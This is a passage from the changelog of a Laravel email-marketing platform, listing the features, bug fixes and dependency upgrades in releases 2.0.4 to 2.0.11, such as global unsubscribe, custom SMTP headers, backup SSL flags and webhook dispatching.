  - Verified while investigating the reported `[[unsubscribe_global]]` "empty href" symptom: the controller (`URL::signedRoute(...)`) and the registered route both already use the name `subscriber.unsubscribe.global.process`, so the signed URL generates correctly in the current build — no route-name change was required.
  - **File:** `app/Http/Controllers/UnsubscribeController.php`

- **Mailing lists — Advanced "Bounce Scope" & "Soft Bounce Threshold" settings were never saved (GitHub #14 follow-up):**
  - The list settings form sent `settings.advanced.bounce_scope` and `settings.advanced.soft_bounce_threshold`, but the controllers' validation rules only whitelisted `settings.advanced.bounce_analysis`. Since Laravel's `$request->validate()` returns **only** the keys it has rules for — and that validated array is exactly what gets persisted — both fields were silently stripped on every save. The UI showed the "settings saved" confirmation while the values snapped back to their defaults ("Per list" and `3`). Added the missing rules (`bounce_scope` → `in:list,global`, `soft_bounce_threshold` → `integer|min:1|max:10`) so the values now persist. Applied consistently to list creation, list update, and the global default settings.
  - **Files:** `app/Http/Controllers/MailingListController.php` (`store()`, `update()`), `app/Http/Controllers/DefaultSettingsController.php`

- **Backup — mysqldump aborts with "unknown variable 'ssl-mode=DISABLED'" (GitHub #11 follow-up):**
  - The MySQL-8.0 SSL fix added `--ssl-mode=DISABLED` to the `dump` config, but the app image ships the **MariaDB** client (`default-mysql-client`), whose `mysqldump` doesn't recognize that MySQL-client-only flag and aborts immediately. Switched the extra option to the MariaDB-compatible `--ssl=0`, which matches the `[client] ssl=0` already written to `/etc/my.cnf` in the image. Backups no longer crash on the dump step.
  - **File:** `config/database.php`

- **Message editor — "Select by tag" quick-select no longer submits the form:**
  - The tag quick-select buttons in the message recipients panel were missing `type="button"`, so inside the surrounding `<form>` they defaulted to `type="submit"`. Clicking a tag saved the message and redirected to the list ("kicked out" of create/edit) instead of selecting the lists associated with that tag. Added `type="button"` so the button only runs `toggleByTag()`, which selects all lists for the tag (adding any missing) or deselects them if all were already selected.
  - **File:** `resources/js/Pages/Message/Create.vue`

## [2.0.11] – Short Description

**Release date:** 2026-05-02

### Added

- **Tags — Optional Description Field:**
  - Added an optional `description` field to tags, allowing users to document the purpose and intended usage of each tag. This prevents confusion over time as the number of tags grows.
  - **Database migration:** Added nullable `text` column `description` to the `tags` table.
  - **Tag model:** Added `description` to the `$fillable` array.
  - **TagController (web):** Updated `store()` and `update()` validation and mass assignment to accept `description` (max 1000 characters).
  - **TagResource (API):** Added `description` to the API response payload for `GET /api/v1/tags`.
  - **Frontend (`Tag/Index.vue`):** Added a textarea input in the tag create/edit form with placeholder and help text. Tag pills now display the description as a native browser tooltip on hover.
  - **Localization:** Added `tags.fields.description`, `tags.fields.description_placeholder`, and `tags.fields.description_help` translation keys in EN, PL, DE, ES.
  - **Files:** `database/migrations/2026_05_02_113605_add_description_to_tags_table.php` [NEW], `app/Models/Tag.php`, `app/Http/Controllers/TagController.php`, `app/Http/Resources/Api/V1/TagResource.php`, `resources/js/Pages/Tag/Index.vue`, `resources/js/locales/{en,pl,de,es}.json`

- **Global Unsubscribe — Master Opt-Out for Multi-List Subscribers (GitHub #15):**
  - Implemented a **Global Unsubscribe (Master Opt-Out)** feature that allows subscribers who belong to multiple mailing lists to unsubscribe from **all** lists in a single action, preventing "spam fatigue" when a user receives messages from multiple lists and wants to stop all communications at once.
  - **New `[[unsubscribe_global]]` placeholder:** Added a new placeholder that can be used in email templates to generate a signed URL leading directly to the Global Unsubscribe confirmation page. When clicked, subscribers see a two-option page: **"Unsubscribe from Everything"** (removes from all lists immediately) or **"Manage My Preferences"** (redirects to the preferences page for granular control).
  - **`UnsubscribeController` — Two new methods:**
    - Rewrote `globalUnsubscribe()` to render a dedicated confirmation page with two clear action buttons instead of silently redirecting to the preferences page.
    - Added `globalUnsubscribeProcess()` that performs the bulk unsubscribe — iterates over all active subscriptions and sets each to `unsubscribed`. Dispatches `SubscriberUnsubscribed` event per-list with reason `global_unsubscribe` to ensure all automations are triggered correctly.
  - **`PlaceholderService` — New link generator:**
    - Added `generateGlobalUnsubscribeLink()` method that creates a signed URL for the global unsubscribe route.
    - Registered `unsubscribe_global` in the system placeholders registry so it appears in the template editor's placeholder picker.
    - Integrated the new placeholder into both `processEmailContent()` and `processEmailContentWithWebinar()` so it is automatically available in all email sending contexts.
  - **Route:** Added `GET /unsubscribe/{subscriber}/process-all` as a new signed route (`subscriber.unsubscribe.global.process`).
  - **System pages:** Added fallback content for `unsubscribe_global_confirm` (two-button choice page) and `unsubscribe_global_success` (confirmation page with count of unsubscribed lists). These can be overridden via SystemPage entries in the database.
  - **UI:** Extended `system-page.blade.php` with `.btn-danger`, `.btn-outline`, `.btn-group`, and `.text-muted` CSS classes for the two-button layout.
  - **GDPR Compliance:** The global unsubscribe action is immediate (no confirmation email required), fully transparent, and honors the subscriber's right to opt out of all communications in a single click.
  - **Files:** `app/Http/Controllers/UnsubscribeController.php`, `app/Services/PlaceholderService.php`, `routes/web.php`, `resources/views/forms/system-page.blade.php`

- **Custom SMTP Headers — GUI & API Support (GitHub #16):**
  - Implemented full support for **custom SMTP headers** on outgoing emails, configurable both via the Mailbox settings UI and the email sending API. This enables headers like `Feedback-ID` for Google Postmaster Tools deliverability monitoring.
  - **Database migrations:** Added `custom_headers` JSON column to `mailboxes` table (persistent per-server headers) and `messages` table (per-message API-injected headers).
  - **Mailbox model:** Added `custom_headers` to `$fillable` and `$casts` (as `array`).
  - **Message model:** Added `custom_headers` to `$fillable` and `$casts` (as `array`).
  - **MailboxController:** Updated `index()` to expose `custom_headers` in Inertia data, and `store()`/`update()` to validate and persist custom header key-value pairs (`custom_headers.*.key`, `custom_headers.*.value`).
  - **EmailController (API):** Added optional `headers` object parameter to `POST /api/v1/email/send` and `POST /api/v1/email/batch` endpoints. Headers are validated (`headers.*` string, max 1024 chars) and stored as `custom_headers` on the Message model.
  - **SendEmailJob — 3-tier header merge:** Extended `resolveHeaders()` with a hierarchical merge strategy: Global User Settings → List Settings → Mailbox Custom Headers → API Per-Message Headers. Later tiers override earlier ones for the same key. All custom header values support placeholder replacement (e.g., `[[subscriber_email]]`).
  - **Forbidden header blacklist:** Headers `From`, `To`, `CC`, `BCC`, `Subject`, `Date`, `MIME-Version`, `Content-Type`, `Content-Transfer-Encoding`, `Message-ID`, and `Return-Path` are silently filtered to prevent spoofing or MIME structure corruption.
  - **Frontend:** Added a "Custom SMTP Headers" section to the Mailbox settings modal in `Settings/Mailboxes/Index.vue` with a dynamic key-value pair editor (add/remove rows, placeholder hints for `Feedback-ID`).
  - **Localization:** Full translations for custom headers UI section in EN, PL, DE, ES (`mailboxes.custom_headers.*` — 8 keys per locale).
  - **Files:** `database/migrations/2026_05_02_090000_add_custom_headers_to_mailboxes.php`, `database/migrations/2026_05_02_090100_add_custom_headers_to_messages.php`, `app/Models/Mailbox.php`, `app/Models/Message.php`, `app/Http/Controllers/MailboxController.php`, `app/Http/Controllers/Api/V1/EmailController.php`, `app/Jobs/SendEmailJob.php`, `resources/js/Pages/Settings/Mailboxes/Index.vue`, `lang/{en,pl,de,es}/mailboxes.php`

### Fixed

- **API Keys — Missing Permission Scope Labels in UI (GitHub #9):**
  - Added missing `email:read`, `email:write`, `funnels:read`, and `funnels:write` entries to the `permissionLabels` map in `Settings/ApiKeys/Index.vue`. These scopes were added to the backend `ApiKey::PERMISSIONS` in v2.0.10 but were not reflected in the frontend, causing them to render without icons or labels in the API key management panel.
  - Added corresponding translation keys (`email_read`, `email_write`, `funnels_read`, `funnels_write`) to all 4 locale files (EN, PL, ES, DE) under `api_keys.permissions`.
  - Icons: 📬/📤 for Email scopes, 🔄 for Funnel scopes.

- **Docker — Backup Fails with Exitcode 2 (SSL Error) on MySQL 8.0 (GitHub #11):**
  - Fixed `mysqldump: Got error: 2026: "TLS/SSL error: self-signed certificate in certificate chain"` when running backups in Docker with MySQL 8.0. Root cause: MySQL 8.0 auto-generates self-signed SSL certificates, which the MariaDB client (`default-mysql-client`) in the app container rejects during `mysqldump`.
  - **Dockerfile:** Added `/etc/my.cnf` with `[client] ssl=0` to globally disable SSL certificate verification for the MySQL client. This is safe for internal Docker network connections where traffic never leaves the bridge network.
  - **Database config:** Added `dump` key to the `mysql` connection in `config/database.php` with `--ssl-mode=DISABLED` extra option for `spatie/db-dumper`. Configurable via new `MYSQL_DUMP_SSL` env variable (default: `false`). Also enabled `useSingleTransaction` for consistent InnoDB dumps.
  - **Backup temp directory:** Fixed `storage/app/backup-temp` permission errors by creating the directory with `775` permissions in both the Dockerfile and `docker-entrypoint.sh` (since `storage/app` is a Docker volume that may not retain image-created directories).
  - **`.env.example`:** Documented the new `MYSQL_DUMP_SSL=false` variable with explanation.

- **n8n Node — Critical Payload Mapping Issues When Sending Emails via API (GitHub #12):**
  - **Bug 1 — Validation failure when sending to a mailing list:** Fixed `POST /api/v1/email/batch` rejecting requests that use `contact_list_ids` (array) instead of the legacy `list_id` (integer). The n8n node sends `contact_list_ids: [1, 2]` (v2 format), but the endpoint only accepted `list_id: 1`. Added `contact_list_ids` as an accepted parameter with automatic normalization. Now supports both single-list (`list_id`) and multi-list (`contact_list_ids`) targeting.
  - **Bug 2 — Missing sending server (mailbox) on created messages:** Fixed `POST /api/v1/email/send` and `POST /api/v1/email/batch` not recognizing `sending_server_id` sent by the n8n node. The API expected `mailbox_id` but n8n uses the term "Sending Server" (`sending_server_id`). Added `sending_server_id` as an accepted alias that is automatically normalized to `mailbox_id`.
  - **File:** `app/Http/Controllers/Api/V1/EmailController.php`

- **Broadcasts — Scheduled Messages to Empty Lists Remain Active Indefinitely (GitHub #13):**
  - Fixed a logic bug where broadcasts scheduled to empty mailing lists stayed in "Scheduled" (`Zaplanowana`) status forever. The CRON queue processor (`CronScheduleService`) continuously called `syncPlannedRecipients()` on active scheduled messages, which for broadcasts with `sent_count == 0` would add any new subscribers as planned recipients. This meant that if a subscriber was added to the target list days or weeks later, they would immediately receive the outdated broadcast — a form of "email bombing."
  - **Root cause:** Broadcast completion was only checked inside `SendEmailJob::markQueueEntryAsSent()` when `pendingCount === 0`. If a broadcast targeted an empty list, no `SendEmailJob` was ever dispatched, so the completion check never ran.
  - **Fix:** Added a post-sync guard in `CronScheduleService::processQueue()` (email and SMS paths) that checks if a broadcast has zero pending queue entries after synchronization. If so, and the message status is still `scheduled`, it is immediately marked as `sent`. This handles both the "empty list" scenario (`totalEntries === 0`) and the edge case where all entries have already been processed but the status wasn't updated.
  - **Files:** `app/Services/CronScheduleService.php`

- **Mailboxes — IMAP Bounce Settings UI Missing (GitHub #14):**
  - Fixed the IMAP bounce monitoring settings being invisible in the Mailboxes settings UI, despite full backend support since v2.0.5. The `Index.vue` component was missing the form fields and modal section for configuring bounce monitoring.
  - **Root cause:** The Vue component (`resources/js/Pages/Settings/Mailboxes/Index.vue`) was never updated to include input fields for the bounce IMAP configuration when the feature was introduced in v2.0.5. The backend (controller, model, migrations, Artisan command, translations) was fully implemented.
  - **Fix:** Added a complete "Bounce Mailbox Monitoring" section to the mailbox configuration modal in `Index.vue`:
    - Extended the `form` object with `bounce_enabled`, `bounce_imap_host`, `bounce_imap_port`, `bounce_imap_encryption`, `bounce_imap_username`, `bounce_imap_password`, and `bounce_imap_folder` fields.
    - Added an enable/disable toggle with smooth animated transition for the IMAP configuration fields.
    - Added input fields for IMAP Host, Port, Encryption (SSL/TLS/None), Folder, Username, and Password (with visibility toggle).
    - Added "Test IMAP Connection" button that calls the existing `test-bounce` endpoint.
    - Added display of last scan timestamp and bounce count when available.
    - Section is only visible in edit mode for non-Gmail providers.
    - Credentials (username/password) are left blank on edit to match the existing SMTP credentials pattern (leave empty to keep existing).
  - **File:** `resources/js/Pages/Settings/Mailboxes/Index.vue`

- **Webhooks — System Non-Functional for All Real Events (GitHub #20):**
  - Fixed the webhook system failing to trigger for any real-life events (`subscriber.created`, `subscriber.unsubscribed`, `subscriber.bounced`, `subscriber.tag_added`, `subscriber.tag_removed`). While the manual "Test Webhook" button worked correctly, no actual subscriber lifecycle events produced webhook deliveries or `webhook_logs` entries.
  - **Root cause:** The `WebhookDispatcher` service was only called inline from two specific code paths: the **API controller** (`Api\V1\SubscriberController`) and `FormSubmissionService`. All other entry points — **web UI subscriber creation**, **unsubscribe links**, **bounce processing**, **tag management**, and **CSV import** — dispatched internal Laravel events (`SubscriberSignedUp`, `SubscriberUnsubscribed`, `EmailBounced`, `TagAdded`, `TagRemoved`) for automation processing but never invoked the `WebhookDispatcher`.
  - **Fix:** Created a new **`DispatchWebhooksListener`** that listens to all subscriber-lifecycle Laravel events centrally and dispatches the corresponding webhooks via `WebhookDispatcher`. This listener is registered in `EventServiceProvider` alongside the existing `TriggerAutomationsListener`, ensuring webhooks fire regardless of the entry point (web UI, API, forms, unsubscribe links, bounces, tags, CSV import). The listener maps each event to its webhook event type and constructs standardized payloads including subscriber data, list context, and event-specific metadata (bounce type/reason, tag name, unsubscribe reason).
  - **Events now covered:** `subscriber.created`, `subscriber.subscribed`, `subscriber.unsubscribed`, `subscriber.bounced`, `subscriber.tag_added`, `subscriber.tag_removed`.
  - **Files:** `app/Listeners/DispatchWebhooksListener.php` [NEW], `app/Providers/EventServiceProvider.php`

- **Subscribers — Soft-Deleted Subscriber Restoration Brings Back All Previous List Associations (GitHub #17):**
  - Fixed a critical logic flaw where re-creating a previously soft-deleted subscriber via the API (`POST /api/v1/subscribers`), batch endpoint (`POST /api/v1/subscribers/batch`), subscription forms, or CSV import would silently restore all old mailing list associations. This caused the subscriber to receive messages from lists they were not intentionally re-added to — a form of "email bombing."
  - **Root cause:** When a subscriber was deleted via `DELETE /api/v1/subscribers/{id}` (Soft Delete) and later re-added, the API controller called `$existing->restore()` without clearing stale `contact_list_subscriber` pivot records. The web UI controller (`SubscriberController@store`) already handled this correctly by calling `->contactLists()->detach()` after restoration, but the API, Form, and Import code paths did not.
  - **Fix:** Implemented a "clean slate" restoration pattern across all four affected code paths. After `restore()`, the system now: (1) detaches all existing contact list associations (`contactLists()->detach()`), (2) deletes all pending message queue entries (`MessageQueueEntry::where(...)->delete()`) to prevent stale autoresponder sequences from firing, and (3) resets the `subscribed_at` timestamp. The subscriber is then attached only to the list(s) specified in the current request.
  - **Files:** `app/Http/Controllers/Api/V1/SubscriberController.php` (store + batch), `app/Services/Forms/FormSubmissionService.php`, `app/Http/Controllers/SubscriberController.php` (import)

## [2.0.10] – Short Description

**Release date:** 2026-04-13

### Fixed

- **Automations — Modal Buttons Hidden Behind Backdrop Overlay:**
  - Fixed Duplicate, Delete, and Restore Defaults confirmation modals on the `/automations` page having their buttons unclickable due to the backdrop overlay rendering on top of the modal content. Same root cause as the global `Modal.vue` fix in v2.0.9 — the inline modals in `Automations/Index.vue` were missing `relative z-[51]` on the modal content container, causing the `fixed inset-0 bg-gray-500 bg-opacity-75` backdrop to cover the buttons. Added `relative z-[51]` to all three modal content containers.

- **Template Builder / Editor — Relative Image URLs in Emails (GitHub #6):**
  - Fixed uploaded images in the email editor ("Wgraj obraz" / "Click to upload image") being saved with relative paths (`/storage/templates/images/...`) instead of absolute URLs. Since email clients cannot resolve relative paths, images appeared broken in received emails. Root cause: `TemplateBuilderController::uploadImage()` returned a plain relative path without prepending `APP_URL`. Now uses `config('app.url')` to generate absolute URLs (e.g., `https://yourdomain.com/storage/templates/images/xyz.png`). Images uploaded via the Media Library were not affected.

- **Dark Mode — Stats Page Month/Year Selector Invisible Text (GitHub #7):**
  - Fixed month and year `<select>` dropdowns on the Global Stats page (`/settings/stats`) having invisible text in Dark Mode. Root cause: the selects had no explicit `dark:text-*` class, so the text color defaulted to a dark value that was invisible against the dark background (`dark:bg-slate-800`). Added `text-slate-900 dark:text-white` to both selects.

- **Dark Mode — Subscribers Import Column Mapping Dropdown Unstyled (GitHub #7):**
  - Fixed the column mapping `<select>` on the Subscribers Import page (`/subscribers/import`) appearing with a bright background when focused in Dark Mode. Added `dark:focus:border-indigo-400 dark:focus:bg-slate-800` to maintain dark styling on focus. Also added a global `color-scheme: dark` rule for all `<select>` elements in dark mode to ensure native `<option>` dropdowns render with a dark background.

- **API Documentation — Incomplete POST /api/v1/subscribers Reference (GitHub #8):**
  - Fixed the `POST /api/v1/subscribers` endpoint documentation in `docs/API_DOCUMENTATION.md` which was missing a formal parameter table. Previously only showed a JSON example and a minimal cURL with just `email` and `contact_list_id`. Added a complete parameter reference table listing all 12 accepted fields (`email`, `contact_list_id`, `first_name`, `last_name`, `phone`, `status`, `source`, `tags`, `custom_fields`, `ip_address`, `user_agent`, `device`) with types, required flags, and descriptions. Expanded the JSON example and cURL to include more fields. Also added a note about duplicate handling behavior (200 vs 201). Updated the in-app API example on the API Keys settings page to include `first_name` and `last_name` in the sample cURL command.

- **API — Missing Permission Scopes Cause 403 for n8n Node and API Clients (GitHub #9):**
  - Fixed `403 Forbidden - API key does not have email:read permission` (and `email:write`, `funnels:read`, `funnels:write`) errors when using the dedicated n8n node or any API client with "All Permissions" API keys. Root cause: the `ApiKey::PERMISSIONS` constant (used as the default when creating keys, and as the validation whitelist when updating them) was missing `email:read`, `email:write`, `funnels:read`, and `funnels:write`. These scopes were added to the controllers (`EmailController`, `FunnelController`) but never registered in the model's permission registry. As a result, even "All Permissions" keys lacked these scopes, and the `hasPermission()` check always returned `false`. Added the 4 missing permissions to the `PERMISSIONS` constant. **Note:** Existing API keys created before this fix will need to be re-created or manually updated (via Settings → API Keys → Edit Permissions) to include the new scopes.


- **Mailing List / SMS List Deletion — 404 Error When Deleting List With Subscribers (GitHub #10):**
  - Fixed `404 NOT FOUND` error when attempting to permanently delete a mailing list or SMS list that contains subscribers via the "Usuń trwale subskrybentów i listę" option. Root cause: `MailingListController::destroy()` and `SmsListController::destroy()` used `$request->has('transfer_to_id')` to check whether subscribers should be transferred. However, Inertia.js v2 `form.delete()` sends all form fields (including empty ones) as query parameters, so `transfer_to_id` was always present as an empty string `""`. Since `$request->has()` returns `true` for empty strings, the code entered the transfer branch and called `findOrFail('')`, which threw a `ModelNotFoundException` (404). Changed both controllers to use `$request->filled('transfer_to_id')`, which correctly ignores empty/null values and allows the `force_delete` branch to execute.


## [2.0.9] – Short Description

**Release date:** 2026-04-01

### Fixed

- **Modal Overlay — Content Hidden Behind Backdrop:**
  - Fixed all modal dialogs (Delete, Copy, and others) having their content hidden behind the semi-transparent backdrop overlay. Root cause: the modal content container in `Modal.vue` had default `static` positioning, causing the `absolute inset-0` backdrop (`bg-gray-500 opacity-75`) to render on top of it. Added `relative z-[51]` to the modal content container to create a proper stacking context and ensure the modal body always renders above the backdrop.

## [2.0.8] – Short Description

**Release date:** 2026-03-31

### Fixed

- **Mailing Lists — Grid View Action Buttons Unresponsive:**
  - Fixed all action buttons (Subscribers, Create Message, Edit, Clone, Delete) on mailing list cards being unclickable. Root cause: the list name `<Link>` contained a `<span class="absolute inset-0">` overlay that covered the entire card (which has `position: relative`), intercepting all click events and redirecting to the edit page. Added `relative z-10` to the action buttons container to elevate them above the overlay.

## [2.0.7] – Short Description

**Release date:** 2026-03-31

### Changed

- **Tailwind CSS v3 → v4 Migration:**
  - Migrated from Tailwind CSS v3 to v4 with new CSS-native configuration approach.
  - Replaced `@tailwind base/components/utilities` directives with `@import "tailwindcss"` in `app.css`.
  - Added `@custom-variant dark (&:where(.dark, .dark *))` to preserve class-based dark mode toggling (replaces `darkMode: 'class'` from `tailwind.config.js`).
  - Added `@theme` block with font-family configuration (replaces `theme.extend` from `tailwind.config.js`).
  - Converted `@layer utilities` custom classes to `@utility` syntax.
  - Removed `tailwind.config.js` and `postcss.config.js` (no longer needed in Tailwind v4).
  - Added `@tailwindcss/vite` plugin to `vite.config.js` (replaces PostCSS-based integration).
  - Added `@reference "tailwindcss"` directive to Vue components with `<style scoped>` blocks using `@apply` (Builder, Code, Stats, Cron/Index).

- **Frontend Dependency Updates:**
  - Upgraded Vite from v7 to v8.
  - Upgraded `laravel-vite-plugin` from v2 to v3.
  - Upgraded `@tailwindcss/vite` from v4.0.0 to v4.2.2.
  - Upgraded `@vitejs/plugin-vue` from v6.0.3 to v6.0.5.
  - Upgraded Vue from v3.4.0 to v3.5.31.
  - Upgraded `vue-i18n` from v9.14.5 to v11.3.0.
  - Upgraded `axios` from v1.11.0 to v1.14.0 (moved from devDependencies to dependencies).
  - Upgraded all `@tiptap/*` packages from v3.13–3.14 to v3.21.
  - Upgraded `laravel-echo` from v2.2.7 to v2.3.1.
  - Upgraded `marked` from v17.0.3 to v17.0.5.
  - Upgraded `pusher-js` from v8.4.0 to v8.4.3.
  - Pinned `@inertiajs/vue3` to v2.x (v3.0 requires backend Inertia v3 upgrade).
  - Removed `autoprefixer` and `postcss` (no longer needed with Tailwind v4).
  - Removed `@tailwindcss/forms` (Tailwind v4 includes form styles natively).

- **Backend Dependency Updates:**
  - Upgraded `laravel/framework` from v12.43.1 to v12.56.0.
  - Upgraded `dedoc/scramble` from v0.13.8 to v0.13.17.
  - Upgraded `laravel/reverb` from v1.7.0 to v1.9.0.
  - Upgraded `laravel/sanctum` from v4.2.1 to v4.3.1.
  - Upgraded `laravel/breeze` from v2.3.8 to v2.4.1.
  - Upgraded `laravel/pail` from v1.2.4 to v1.2.6.
  - Upgraded `laravel/pint` from v1.26.0 to v1.29.0.
  - Upgraded `laravel/sail` from v1.51.0 to v1.55.0.
  - Upgraded `league/csv` from v9.27.1 to v9.28.0.
  - Upgraded `nunomaduro/collision` from v8.8.3 to v8.9.1.
  - Upgraded `tightenco/ziggy` from v2.6.0 to v2.6.2.
  - Upgraded `bacon/bacon-qr-code` from v3.0.3 to v3.0.4.

### Fixed

- **Mailbox Reputation Migration — NOT NULL Constraint Violation:**
  - Fixed `SQLSTATE[23000]: Integrity constraint violation: 1048 Column 'reputation_overall' cannot be null` error during migration `2026_03_30_081500`. The migration attempted to reset `reputation_overall` to `null`, but the column has a `NOT NULL` constraint with a default value of `'unchecked'`. Changed the reset value from `null` to `'unchecked'`.

- **Docker — Route Cache `CompiledRouteCollection` Error:**
  - Fixed `RouteCacheCommand::buildRouteCacheFile(): Argument #1 ($routes) must be of type RouteCollection, CompiledRouteCollection given` error during container startup. Root cause: `docker-entrypoint.sh` ran `php artisan route:cache` without clearing the existing cache first. When a compiled route cache already exists, Laravel loads `CompiledRouteCollection` instead of fresh `RouteCollection`, causing a `TypeError`. Added `php artisan route:clear` before `route:cache` in the entrypoint.

### Security

- **PHPUnit — Unsafe Deserialization (CVE-2026-24765):**
  - Upgraded `phpunit/phpunit` from v11.5.46 to v11.5.55 to fix a high-severity vulnerability in PHPT code coverage handling that could allow unsafe deserialization.

- **PsySH — Local Privilege Escalation (CVE-2026-25129):**
  - Upgraded `psy/psysh` from v0.12.18 to v0.12.22 to fix a medium-severity vulnerability where a `.psysh.php` file in the current working directory could be auto-loaded, enabling local privilege escalation.

## [2.0.6] – Short Description

**Release date:** 2026-03-30

### Fixed

- **Mailbox Reputation — False Blacklist Positives:**
  - Fixed all mailboxes being incorrectly flagged as "Na czarnej liście!" (Blacklisted). Root cause: Spamhaus, SURBL, and URIBL return special error IPs (e.g., `127.255.255.254`) when queried from public/shared DNS resolvers (Google DNS, Cloudflare). The `checkDomainDnsbl()` method treated any DNS response as "listed". Now validates response IPs and filters out known error/block/test ranges before determining listing status.
  - Migration resets all existing reputation data so the corrected logic can re-evaluate on next check.

- **Mailbox Reputation — "Error checking reputation" Button Failure:**
  - Fixed the "Check Reputation" button in Mailbox settings returning an error. Root cause: frontend called `route("mailboxes.check-reputation")` but the actual route name is `settings.mailboxes.check-reputation` (due to the `Route::prefix('settings/mailboxes')->name('settings.mailboxes.')` group). Updated `Mailboxes/Index.vue` to use the correct route name.

- **Brain — Weekly Digest AI Report Crash (`AiService::chat()` undefined):**
  - Fixed `Call to undefined method App\Services\AI\AiService::chat()` error in `WeeklyDigestService::generateAiReport()`. Replaced the non-existent `chat()` call with the correct pattern: `getDefaultIntegration()` + `generateContent()` with `AiService::prependDateContext()`, matching the established calling convention used by `BaseAgent::callAi()` and `SituationAnalyzer`.

- **Brain — CampaignAgent Plan Creation Crash (`Data too long for column 'intent'`):**
  - Fixed `SQLSTATE[22001]: String data, right truncated: 1406 Data too long for column 'intent'` in `ai_action_plans` table. The `intent` column was `VARCHAR(255)` but AI-generated intent descriptions (especially from cron tasks and situation analysis) regularly exceed this limit. Migration changes the column type to `TEXT`.

## [2.0.5] – Short Description

**Release date:** 2026-03-13

### Added

- **IMAP Bounce Mailbox Monitor:**
  - **Automatic Bounce Detection:** New system that monitors a dedicated IMAP mailbox for bounce-back emails (DSN — Delivery Status Notifications) and automatically marks subscribers as bounced. Designed for users sending via custom SMTP providers where webhook-based bounce handling is not available.
  - **BounceMailboxService:** Connects to IMAP mailboxes using `webklex/php-imap` (pure PHP, no `ext-imap` required), parses RFC 3464 DSN messages, classifies bounces as hard (5.1.x, 5.2.x, 5.5.x) or soft (4.x.x), and processes them via the shared `BounceProcessingService`.
  - **BounceProcessingService:** Extracted shared bounce processing logic from `BounceController` into a reusable service. Handles marking subscribers as bounced (hard bounces or soft bounces exceeding threshold) and dispatching `EmailBounced` events. Used by webhooks, IMAP scanner, and inline SMTP detection.
  - **Inline SMTP Error Detection:** `SendEmailJob` now catches synchronous SMTP rejections (5xx hard bounces, 4xx soft bounces) during sending and processes them immediately via `BounceProcessingService`, without waiting for the IMAP scan.
  - **Return-Path Header:** When bounce monitoring is enabled, outgoing emails automatically include a `Return-Path` header pointing to the configured bounce mailbox, ensuring DSN replies are routed correctly. Supported in both `SmtpProvider` and `NmiProvider`.
  - **Artisan Command:** New `bounce:process-mailboxes` command with `--dry-run` and `--mailbox` options for manual scanning and debugging.
  - **CRON Integration:** `bounce:process-mailboxes` registered in the scheduler to run every 5 minutes automatically.
  - **IMAP Connection Test:** New `POST /settings/mailboxes/{mailbox}/test-bounce` endpoint for testing IMAP connectivity from the UI.
  - **Database Migration:** Added `bounce_enabled`, `bounce_imap_host`, `bounce_imap_port`, `bounce_imap_encryption`, `bounce_imap_credentials` (encrypted), `bounce_imap_folder`, `bounce_last_scanned_at`, and `bounce_last_scan_count` columns to the `mailboxes` table.
  - **MailboxController:** Updated to expose bounce configuration fields in the index response, handle bounce settings in the update method, and provide the `testBounce` endpoint.
  - **Dependency:** Added `webklex/php-imap` ^6.2 (installed automatically via `composer install` during updates).
  - **Localization:** Full translations for bounce mailbox monitoring UI in PL, EN, DE, ES.

- **Mailbox Reputation Monitor (Domain Blacklist Checking):**
  - **MailboxReputationService:** New service that checks sender domains (extracted from `from_email`) against 7 DNS-based blacklists: Spamhaus DBL, SURBL, URIBL, Spamhaus ZRD, Barracuda Domain BL, SEM FRESH, and SEM URIBL. Supports all mailbox providers (SMTP, SendGrid, Gmail).
  - **Intelligent Caching:** Results are cached per domain to avoid redundant DNS lookups when multiple mailboxes share the same sending domain.
  - **Adaptive Check Frequency:** Mailboxes with `critical` or `warning` status are re-checked every 4 hours; `clean` mailboxes every 12 hours.
  - **Database Migration:** Added `reputation_status` (JSON), `reputation_checked_at` (timestamp), and `reputation_overall` (string) columns to the `mailboxes` table.
  - **Mailbox Model:** Added reputation fields to `$fillable` and `$casts`, plus helper methods: `isBlacklistedDomain()`, `getDomain()`, `scopeNeedsReputationCheck()`.
  - **Artisan Command:** New `mailbox:check-reputation` command with `--mailbox` option for checking individual or all mailboxes.
  - **CRON Integration:** `mailbox:check-reputation` scheduled to run every 6 hours automatically.
  - **API Endpoint:** New `POST /mailboxes/{mailbox}/check-reputation` for manual on-demand reputation checks from the UI.
  - **Frontend UI:** Added reputation status badge (✅ Clean / ⚠️ Warning / 🔴 Blacklisted) to mailbox cards, shield button for manual checks, and a detailed results modal showing per-blacklist status with severity levels and delist URLs.
  - **Localization:** Full translations for reputation monitoring UI in PL, EN, DE, ES.

- **Stripe — Sync Products from Dashboard:**
  - Added `syncProducts()` method to `StripeService` that fetches all active products and their prices from Stripe API and imports/updates them in the local database, matching by `stripe_product_id`.
  - Added `sync()` action in `StripeProductController` with success/error flash messages.
  - Added `POST /settings/stripe-products/sync` route.
  - Added "Sync from Stripe" button with animated loading spinner to `StripeProducts/Index.vue` (header and empty state).
  - Localization: Added `sync_from_stripe`, `syncing`, `sync_success`, `sync_failed` translation keys in PL, EN.

### Fixed

- **Polar — Product Creation Not Working:**
  - Fixed `PolarService::createProduct()` which incorrectly used a two-step API approach (create product, then create price separately via `/v1/prices`). The Polar API requires prices to be included inline within the product creation payload as a `prices` array. Rewrote to use a single API call with inline prices.
  - Fixed missing `recurring_interval` field at the product level for subscription products.
  - Fixed `createCheckoutSession()` using deprecated payload structure — updated to use `/v1/checkouts/custom/` endpoint with correct parameters.
  - Added `Content-Type: application/json` header to all Polar API requests.
  - Improved error extraction from Polar API responses to display user-friendly error messages.
  - Added `syncProducts()` method to import existing products from Polar dashboard to local database.
  - Added `getProduct()` method for fetching single product details from Polar API.
  - Added `sync()` action in `PolarProductController` with `POST /settings/polar-products/sync` route.
  - Updated `PolarProducts/Index.vue`: added API error display in create modal, "Sync from Polar" button with loading spinner, edit modal for products, flash messages, and loading states.
  - Enhanced `updateProduct()` to handle price changes (creating new prices) and product archiving.
  - Localization: Added `edit_product`, `is_active`, `description`, `sync_from_polar`, `syncing`, `sync_success`, `sync_failed`, `checkout_url_failed` translation keys in PL, EN.

### Changed

- **BounceController Refactored:** Webhook handlers (SendGrid, Postmark, Mailgun, generic) now delegate to `BounceProcessingService` instead of containing inline bounce processing logic, reducing code duplication.

## [2.0.4] – Short Description

**Release date:** 2026-03-02

### Fixed

- **Pixel — Double Page View Counting (WordPress Plugin):**
  - Removed `netsendo_wp_track_page_view()` function and its `wp_footer` hook from the WordPress plugin. The NetSendo Pixel JavaScript already tracks page views automatically on initialization — the redundant PHP hook was causing every visit to be counted twice.

- **Pixel — Engagement Events Misreported as Page Views:**
